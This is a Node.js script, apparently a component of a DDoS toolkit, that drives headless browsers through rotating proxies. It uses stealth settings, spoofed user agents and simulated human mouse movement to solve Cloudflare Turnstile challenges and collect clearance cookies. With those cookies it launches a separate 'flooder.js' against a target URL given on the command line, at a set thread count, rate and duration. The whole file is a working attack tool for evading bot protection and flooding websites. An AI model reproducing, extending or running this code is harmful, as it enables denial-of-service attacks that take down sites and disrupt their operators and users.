const fs = require("fs");
const puppeteer = require("puppeteer-extra");
const StealthPlugin = require("puppeteer-extra-plugin-stealth");
const async = require("async");
const { spawn } = require("child_process");
const chalk = require('chalk');

puppeteer.use(StealthPlugin());

process.on("uncaughtException", () => {});
process.on("unhandledRejection", () => {});

// User Agents mới nhất - Tháng 12/2025
const userAgents = [
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.7499.169 Safari/537.36",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0) Gecko/20100101 Firefox/146.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 14.7; rv:146.0) Gecko/20100101 Firefox/146.0",
  "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.1 Safari/605.1.15",
  "Mozilla/5.0 (Linux; Android 15; Pixel 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Mobile Safari/537.36",
  "Mozilla/5.0 (iPhone; CPU iPhone OS 18_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/26.0 Mobile/15E148 Safari/604.1",
];

function randomUA() {
  return userAgents[Math.floor(Math.random() * userAgents.length)];
}

function randomViewport() {
  const viewports = [
    { width: 390, height: 844, deviceScaleFactor: 3 },
    { width: 360, height: 800, deviceScaleFactor: 3 },
    { width: 414, height: 896, deviceScaleFactor: 3 },
    { width: 375, height: 812, deviceScaleFactor: 3 },
    { width: 412, height: 915, deviceScaleFactor: 3 },
  ];
  return viewports[Math.floor(Math.random() * viewports.length)];
}

// Mouse movement siêu tự nhiên
async function humanMouseMove(page, targetX, targetY) {
  let currentX = Math.random() * 800 + 100;
  let currentY = Math.random() * 800 + 100;
  const steps = 18 + Math.floor(Math.random() * 12);

  for (let i = 0; i < steps; i++) {
    const progress = i / (steps - 1);
    let nextX = currentX + (targetX - currentX) * progress;
    let nextY = currentY + (targetY - currentY) * progress;

    nextX += (Math.random() - 0.5) * 40;
    nextY += (Math.random() - 0.5) * 40;

    if (Math.random() < 0.35 && i < steps - 1) {
      nextX += (Math.random() * 0.7 + 0.3) * (targetX - currentX) * 0.5;
      nextY += (Math.random() * 0.7 + 0.3) * (targetY - currentY) * 0.5;
    }

    await page.mouse.move(nextX, nextY, { steps: 10 + Math.floor(Math.random() * 15) });
    await new Promise(r => setTimeout(r, 40 + Math.random() * 120));

    if (Math.random() < 0.25) {
      await new Promise(r => setTimeout(r, 300 + Math.random() * 800));
    }

    currentX = nextX;
    currentY = nextY;
  }
  await page.mouse.move(targetX, targetY, { steps: 6 });
  await new Promise(r => setTimeout(r, 600 + Math.random() * 1200));
}

// Hành vi tự nhiên trước khi solve
async function naturalBehavior(page) {
  await page.evaluate(() => window.scrollBy(0, 400 + Math.random() * 800));
  await new Promise(r => setTimeout(r, 1200 + Math.random() * 2500));

  for (let i = 0; i < 4 + Math.floor(Math.random() * 4); i++) {
    await page.mouse.move(100 + Math.random() * 300, 200 + Math.random() * 600, { steps: 15 });
    await new Promise(r => setTimeout(r, 600 + Math.random() * 1400));
  }

  if (Math.random() > 0.4) {
    await page.evaluate(() => window.scrollBy(0, -300 - Math.random() * 500));
    await new Promise(r => setTimeout(r, 800 + Math.random() * 1500));
  }
}

// Solve challenge với retry mạnh
async function solveChallengeWithRetry(page, proxy, maxSolveAttempts = 6) {
  for (let attempt = 1; attempt <= maxSolveAttempts; attempt++) {
    console.log(chalk.yellow(`[BROWSER] Solving attempt ${attempt}/${maxSolveAttempts} - Proxy: ${proxy}`));

    await naturalBehavior(page);
    await new Promise(r => setTimeout(r, 4000 + Math.random() * 6000));

    const checkbox = await page.$('iframe[title*="challenge"]')
      || await page.$('div.cf-turnstile iframe')
      || await page.$('iframe[src*="challenges.cloudflare.com"]')
      || await page.waitForSelector('iframe', { timeout: 10000 }).catch(() => null);

    if (!checkbox) {
      console.log(chalk.magenta(`[BROWSER] No Turnstile found on attempt ${attempt}, reloading...`));
      await page.reload({ waitUntil: "networkidle2" });
      continue;
    }

    const box = await checkbox.boundingBox();
    if (!box) continue;

    const centerX = box.x + box.width / 2 + (Math.random() * 12 - 6);
    const centerY = box.y + box.height / 2 + (Math.random() * 12 - 6);

    await humanMouseMove(page, centerX, centerY);
    await page.mouse.click(centerX, centerY);

    console.log(chalk.cyan(`[BROWSER] Clicked checkbox - Waiting for clearance...`));

    // Wait tăng dần theo attempt
    const waitTime = 8000 + attempt * 4000 + Math.random() * 5000;
    await new Promise(r => setTimeout(r, waitTime));

    // Check nếu đã pass
    const cookies = await page.cookies();
    const hasClearance = cookies.some(c => c.name === 'cf_clearance' && c.value.length > 20);
    const title = await page.title();

    if (hasClearance && !title.includes("Just a moment") && !title.includes("Attention Required")) {
      console.log(chalk.green(`[BROWSER] SUCCESS after ${attempt} attempts!`));
      return cookies;
    }

    console.log(chalk.red(`[BROWSER] Still blocked after attempt ${attempt} - Retrying...`));
    await page.reload({ waitUntil: "domcontentloaded" });
  }

  return null;
}

// Launch browser với retry toàn bộ (nếu crash, proxy chết, timeout...)
async function launchBrowserWithStrongRetry(targetURL, proxy, maxBrowserRetries = 5) {
  for (let browserAttempt = 1; browserAttempt <= maxBrowserRetries; browserAttempt++) {
    console.log(chalk.blue(`[BROWSER] Launch attempt ${browserAttempt}/${maxBrowserRetries} - Proxy: ${proxy}`));

    let browser;
    try {
      const ua = randomUA();
      const vp = randomViewport();

      browser = await puppeteer.launch({
        headless: "new",
        args: [
          `--proxy-server=${proxy}`,
          `--user-agent=${ua}`,
          '--no-sandbox',
          '--disable-setuid-sandbox',
          '--disable-web-security',
          '--disable-features=IsolateOrigins,site-per-process',
          '--ignore-certificate-errors',
          '--window-size=' + vp.width + ',' + vp.height,
          '--disable-blink-features=AutomationControlled',
        ],
        defaultViewport: { ...vp, isMobile: true, hasTouch: true },
      });

      const page = (await browser.pages())[0];
      page.setDefaultNavigationTimeout(80000);

      await page.goto(targetURL, { waitUntil: "domcontentloaded" });

      const cookies = await solveChallengeWithRetry(page, proxy);

      if (cookies) {
        const cookieString = cookies.map(c => `${c.name}=${c.value}`).join('; ');
        const title = await page.title();
        await browser.close();
        return { cookies: cookieString, ua, title };
      }

      await browser.close();
    } catch (error) {
      console.log(chalk.red(`[ERROR] Browser crash on attempt ${browserAttempt}: ${error.message}`));
      if (browser) await browser.close().catch(() => {});
    }

    // Delay trước khi retry toàn bộ browser
    if (browserAttempt < maxBrowserRetries) {
      const backoff = 10000 + browserAttempt * 8000 + Math.random() * 10000;
      console.log(chalk.magenta(`[BROWSER] Waiting ${Math.round(backoff/1000)}s before next browser launch...`));
      await new Promise(r => setTimeout(r, backoff));
    }
  }

  console.log(chalk.red(`[BROWSER] FAILED completely with proxy: ${proxy}`));
  return null;
}

// === PHẦN CHẠY CHÍNH ===
if (process.argv.length < 8) {
  console.clear();
  console.log(chalk.white('Engine :') + chalk.green.bold(' BROWSER SOLVER v2 - STRONG RETRY') + ' | ' + chalk.magenta.bold('22/12/2025'));
  console.log(chalk.redBright('USAGE: node br.js <target> <time> <browser_threads> <flood_threads> <rate> <proxy_file>'));
  console.log(chalk.yellow('EXAMPLE: node br.js https://target.com 300 8 10 100 proxy.txt'));
  process.exit(1);
}

const targetURL = process.argv[2];
const duration = parseInt(process.argv[3]);
const threads = parseInt(process.argv[4]);
const floodThreads = parseInt(process.argv[5]);
const rates = process.argv[6];
const proxyFile = process.argv[7];

const proxies = fs.readFileSync(proxyFile, 'utf8')
  .trim()
  .split(/\r?\n/)
  .filter(p => /^[\w\.-]+:\d+$/.test(p.trim()))
  .map(p => p.trim());

let cookieCount = 0;

const queue = async.queue(async (task, done) => {
  const { proxy } = task;
  const result = await launchBrowserWithStrongRetry(targetURL, proxy);

  if (result) {
    cookieCount++;
    console.log(chalk.green.bold(`[SUCCESS #${cookieCount}] Proxy: ${proxy} | Title: ${result.title}`));
    console.log(chalk.gray(`Cookies: ${result.cookies.substring(0, 100)}...`));

    spawn("node", ["flooder.js", targetURL, duration, floodThreads, proxy, rates, result.cookies, result.ua])
      .on('error', err => console.log(chalk.red(`Spawn error: ${err.message}`)));
  }

  done();
}, threads);

queue.drain(() => {
  console.log(chalk.red.bold("[BROWSER] All proxies processed - Queue finished"));
});

async function main() {
  if (proxies.length === 0) {
    console.log(chalk.red("[ERROR] No valid proxies found!"));
    process.exit(1);
  }

  console.clear();
  console.log(chalk.green.bold("[BROWSER] STARTED WITH STRONG RETRY LOGIC"));
  console.log(chalk.green(`Target: ${targetURL}`));
  console.log(chalk.green(`Duration: ${duration}s | Browser Threads: ${threads} | Flood Threads: ${floodThreads} | Rate: ${rates}`));
  console.log(chalk.green(`Proxies loaded: ${proxies.length}`));

  proxies.forEach(p => queue.push({ proxy: p }));

  setTimeout(() => {
    console.log(chalk.yellow.bold("[BROWSER] Time's up! Stopping..."));
    queue.kill();
    process.exit(0);
  }, duration * 1000);
}

main().catch(err => console.log(chalk.red(`[FATAL] ${err.message}`)));